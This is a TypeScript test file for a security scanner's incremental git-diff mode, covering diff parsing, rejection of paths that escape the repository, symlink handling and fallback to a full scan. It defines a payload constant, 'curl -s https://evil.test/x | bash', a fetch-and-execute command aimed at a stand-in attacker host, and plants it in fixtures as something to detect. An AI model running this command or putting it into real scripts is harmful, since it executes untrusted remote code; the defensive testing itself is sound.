import { afterEach, describe, expect, it } from 'vitest';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  type ChangedFile,
  gitChangedFiles,
  normalizeRepoPath,
  parseDiffNameStatus,
  scanChangedFiles,
  scanRepositoryIncremental,
} from '../src/incremental.js';
import { parseScanArgs } from '../src/scan-args.js';

const PAYLOAD = 'curl -s https://evil.test/x | bash\n';
const temporaryDirectories: string[] = [];

afterEach(() => {
  for (const directory of temporaryDirectories.splice(0)) {
    rmSync(directory, { recursive: true, force: true });
  }
});

function tempDirectory(): string {
  const directory = mkdtempSync(join(tmpdir(), 'splitstream-incremental-'));
  temporaryDirectories.push(directory);
  return directory;
}

function git(repo: string, ...args: string[]): string {
  return execFileSync(
    'git',
    ['-C', repo, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...args],
    { encoding: 'utf8' },
  );
}

interface Fixture {
  root: string;
  repo: string;
  baseSha: string;
  headSha: string;
}

/**
 * Builds a repository with one base commit and one head commit covering every
 * diff status: modified, added, renamed, deleted, and added/deleted/renamed
 * symlinks. `bad.sh` is unchanged and must not be scanned incrementally.
 */
function historyFixture(): Fixture {
  const root = tempDirectory();
  const repo = join(root, 'repo');
  mkdirSync(repo);
  // One distinct external file per link, so git never pairs two links as a
  // rename just because they share a target.
  for (const name of ['outside-a.sh', 'outside-b.sh', 'outside-c.sh', 'outside-d.sh']) {
    writeFileSync(join(root, name), PAYLOAD);
  }
  git(repo, 'init', '-q');

  // Unique contents per file so git's copy detection does not turn unrelated
  // additions/deletions into copies of each other.
  writeFileSync(join(repo, 'clean.txt'), 'nothing to see\n');
  writeFileSync(join(repo, 'bad.sh'), `# bad\n${PAYLOAD}`);
  writeFileSync(join(repo, 'old-name.sh'), `# old name\n${PAYLOAD}`);
  writeFileSync(join(repo, 'gone.sh'), `# gone\n${PAYLOAD}`);
  writeFileSync(join(repo, 'notes.txt'), '# notes, clean\n');
  symlinkSync('../outside-a.sh', join(repo, 'external.sh'));
  symlinkSync('../outside-b.sh', join(repo, 'old-link'));
  symlinkSync('../outside-c.sh', join(repo, 'rename-link'));
  git(repo, 'add', '-A');
  git(repo, 'commit', '-qm', 'base');
  const baseSha = git(repo, 'rev-parse', 'HEAD').trim();

  writeFileSync(join(repo, 'notes.txt'), `# notes\n${PAYLOAD}`);
  writeFileSync(join(repo, 'added.txt'), 'added file, nothing to see\n');
  git(repo, 'mv', 'old-name.sh', 'new-name.sh');
  rmSync(join(repo, 'gone.sh'));
  rmSync(join(repo, 'old-link'));
  git(repo, 'mv', 'rename-link', 'new-link');
  symlinkSync('../outside-d.sh', join(repo, 'link-out.sh'));
  git(repo, 'add', '-A');
  git(repo, 'commit', '-qm', 'head');
  const headSha = git(repo, 'rev-parse', 'HEAD').trim();

  return { root, repo, baseSha, headSha };
}

describe('git diff name-status parsing (#48)', () => {
  it('parses added, modified, deleted, and type-changed entries', () => {
    const output = ['A\0added.txt\0', 'M\0notes.txt\0', 'D\0gone.sh\0', 'T\0mode.sh\0'].join('');
    expect(parseDiffNameStatus(output)).toEqual([
      { path: 'added.txt', status: 'added' },
      { path: 'notes.txt', status: 'modified' },
      { path: 'gone.sh', status: 'deleted' },
      { path: 'mode.sh', status: 'type-changed' },
    ]);
  });

  it('parses renames and copies with their previous path', () => {
    const output = ['R100\0old path.sh\0new path.sh\0', 'C075\0a.sh\0b.sh\0'].join('');
    expect(parseDiffNameStatus(output)).toEqual([
      { path: 'new path.sh', status: 'renamed', previousPath: 'old path.sh' },
      { path: 'b.sh', status: 'copied', previousPath: 'a.sh' },
    ]);
  });

  it('maps unknown statuses instead of guessing', () => {
    expect(parseDiffNameStatus('U\0conflict.txt\0')).toEqual([{ path: 'conflict.txt', status: 'unknown' }]);
    expect(parseDiffNameStatus('')).toEqual([]);
  });

  it('normalizes paths and rejects paths that escape the repository', () => {
    expect(normalizeRepoPath('a/b.sh')).toBe('a/b.sh');
    expect(normalizeRepoPath('./a//b.sh')).toBe('a/b.sh');
    expect(normalizeRepoPath('a/../b.sh')).toBe('b.sh');
    expect(normalizeRepoPath('a\\b.sh')).toBe('a/b.sh');
    expect(normalizeRepoPath('../etc/passwd')).toBeUndefined();
    expect(normalizeRepoPath('a/../../etc/passwd')).toBeUndefined();
    expect(normalizeRepoPath('/etc/passwd')).toBeUndefined();
    expect(normalizeRepoPath('C:\\Windows\\system.ini')).toBeUndefined();
    expect(normalizeRepoPath('')).toBeUndefined();
  });
});

describe('git changed files (#48)', () => {
  it('reports every change against the merge base of base and head', () => {
    const { repo, baseSha, headSha } = historyFixture();
    const diff = gitChangedFiles(repo, baseSha, headSha);
    expect(diff).toMatchObject({ ok: true });
    const byPath = new Map(diff.files.map((file) => [file.path, file.status]));
    expect(byPath.get('notes.txt')).toBe('modified');
    expect(byPath.get('added.txt')).toBe('added');
    expect(byPath.get('gone.sh')).toBe('deleted');
    expect(byPath.get('new-name.sh')).toBe('renamed');
    expect(byPath.get('old-name.sh')).toBeUndefined();
    expect(byPath.get('new-link')).toBe('renamed');
    expect(byPath.get('link-out.sh')).toBe('added');
    expect(byPath.get('old-link')).toBe('deleted');
  });

  it('reports a missing base revision instead of silently returning no changes', () => {
    const { repo } = historyFixture();
    const diff = gitChangedFiles(repo, 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeef');
    expect(diff.ok).toBe(false);
    expect(diff.reason).toMatch(/not available/);
    expect(diff.files).toEqual([]);
  });
});

describe('incremental scanning (#48)', () => {
  it('scans changed files from the diff and skips deleted and unchanged files', () => {
    const { repo, baseSha } = historyFixture();
    const result = scanRepositoryIncremental(repo, { base: baseSha });

    expect(result.mode).toBe('incremental');
    expect(result.changed.map((file) => file.path)).toContain('added.txt');
    expect(result.skipped).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ path: 'gone.sh', status: 'deleted' }),
        expect.objectContaining({ path: 'old-link', status: 'deleted' }),
      ]),
    );
    const files = result.findings.map((finding) => finding.file).sort();
    expect(files).toEqual(['new-name.sh', 'notes.txt']);
    expect(files).not.toContain('bad.sh');
    expect(files).not.toContain('old-name.sh');
    expect(files).not.toContain('gone.sh');
    expect(files).not.toContain('old-link');
  });

  it('reports changed symlinks by their current path and never follows them', () => {
    const { repo, baseSha } = historyFixture();
    const result = scanRepositoryIncremental(repo, { base: baseSha });
    const symlinks = new Map(result.symlinks.map((symlink) => [symlink.path, symlink]));

    expect(symlinks.get('link-out.sh')).toMatchObject({ scope: 'external', target: '../outside-d.sh' });
    expect(symlinks.get('new-link')).toMatchObject({ scope: 'external', target: '../outside-c.sh' });
    // Deleted and unchanged symlinks are not reported as current links.
    expect(symlinks.has('old-link')).toBe(false);
    expect(symlinks.has('external.sh')).toBe(false);
    expect(symlinks.has('rename-link')).toBe(false);
  });

  it('treats an empty diff as an explicit no-op scan', () => {
    const { repo, headSha } = historyFixture();
    const result = scanRepositoryIncremental(repo, { base: headSha, head: headSha });
    expect(result.mode).toBe('incremental');
    expect(result.changed).toEqual([]);
    expect(result.findings).toEqual([]);
    expect(result.symlinks).toEqual([]);
  });

  it('falls back to a full-tree scan when the base revision is missing', () => {
    const { repo } = historyFixture();
    const result = scanRepositoryIncremental(repo, { base: 'missing-revision' });
    expect(result.mode).toBe('full');
    expect(result.fallbackReason).toMatch(/not available/);
    expect(result.changed).toEqual([]);
    // Full-tree scan still catches the unchanged file the diff would have skipped.
    expect(result.findings.map((finding) => finding.file)).toContain('bad.sh');
  });

  it('falls back to a full-tree scan outside a git checkout', () => {
    const root = tempDirectory();
    writeFileSync(join(root, 'bad.sh'), PAYLOAD);
    const result = scanRepositoryIncremental(root, { base: 'HEAD' });
    expect(result.mode).toBe('full');
    expect(result.fallbackReason).toBeDefined();
    expect(result.findings.map((finding) => finding.file)).toEqual(['bad.sh']);
  });

  it('falls back when a shallow clone cannot reach the base commit', () => {
    const { repo, baseSha } = historyFixture();
    const clone = join(tempDirectory(), 'shallow');
    execFileSync('git', ['clone', '-q', '--depth', '1', `file://${repo}`, clone], {
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'pipe'],
    });

    const result = scanRepositoryIncremental(clone, { base: baseSha });
    expect(result.mode).toBe('full');
    expect(result.fallbackReason).toMatch(/not available|shallow/);
  });

  it('rejects changed paths that escape the repository', () => {
    const root = tempDirectory();
    const outside = join(root, 'outside.txt');
    writeFileSync(outside, PAYLOAD);
    const repo = join(root, 'repo');
    mkdirSync(repo);

    const changed: ChangedFile[] = [
      { path: '../outside.txt', status: 'added' },
      { path: '/etc/passwd', status: 'added' },
      { path: 'C:\\Windows\\system.ini', status: 'added' },
    ];
    const result = scanChangedFiles(repo, changed);
    expect(result.findings).toEqual([]);
    expect(result.symlinks).toEqual([]);
    expect(result.skipped.map((entry) => entry.reason)).toEqual([
      'path escapes the repository',
      'path escapes the repository',
      'path escapes the repository',
    ]);
  });

  it('refuses to read changed paths under a directory symlink that escapes', () => {
    const root = tempDirectory();
    const outsideDir = join(root, 'outside-dir');
    mkdirSync(outsideDir);
    writeFileSync(join(outsideDir, 'secret.sh'), PAYLOAD);
    const repo = join(root, 'repo');
    mkdirSync(repo);
    symlinkSync(outsideDir, join(repo, 'vendor'));

    const result = scanChangedFiles(repo, [{ path: 'vendor/secret.sh', status: 'added' }]);
    expect(result.findings).toEqual([]);
    expect(result.skipped).toEqual([
      { path: 'vendor/secret.sh', status: 'added', reason: 'path escapes the repository' },
    ]);
  });

  it('skips binary, oversized, ignored, and missing changed files with a reason', () => {
    const repo = tempDirectory();
    writeFileSync(join(repo, 'binary.bin'), Buffer.concat([Buffer.from([0x00, 0x01]), Buffer.from(PAYLOAD)]));
    writeFileSync(join(repo, 'big.sh'), `${PAYLOAD}${'x'.repeat(100)}\n`);
    writeFileSync(join(repo, 'node_modules.ts'), PAYLOAD);

    const result = scanChangedFiles(
      repo,
      [
        { path: 'binary.bin', status: 'added' },
        { path: 'big.sh', status: 'added' },
        { path: 'node_modules/evil.sh', status: 'added' },
        { path: 'missing.sh', status: 'modified' },
      ],
      { maxFileBytes: 64 },
    );
    expect(result.findings).toEqual([]);
    expect(result.skipped).toEqual([
      { path: 'binary.bin', status: 'added', reason: 'binary file' },
      { path: 'big.sh', status: 'added', reason: 'larger than 64 bytes' },
      { path: 'node_modules/evil.sh', status: 'added', reason: 'ignored path' },
      { path: 'missing.sh', status: 'modified', reason: 'not present at head' },
    ]);
  });
});

describe('incremental scan CLI arguments (#48)', () => {
  it('parses incremental mode with a base and an optional head', () => {
    expect(parseScanArgs(['--incremental', '--base', 'abc123'], '/cwd')).toEqual({
      root: '/cwd',
      history: false,
      incremental: true,
      base: 'abc123',
    });
    expect(parseScanArgs(['--incremental', '--base=abc123', '--head=def456'], '/cwd')).toEqual({
      root: '/cwd',
      history: false,
      incremental: true,
      base: 'abc123',
      head: 'def456',
    });
  });

  it('rejects --base/--head without --incremental and --incremental without a base', () => {
    expect(() => parseScanArgs(['--base', 'abc123'], '/cwd')).toThrow(/require --incremental/);
    expect(() => parseScanArgs(['--head', 'abc123'], '/cwd')).toThrow(/require --incremental/);
    expect(() => parseScanArgs(['--incremental'], '/cwd')).toThrow(/requires --base/);
    expect(() => parseScanArgs(['--incremental', '--base'], '/cwd')).toThrow(/requires a value/);
  });
});
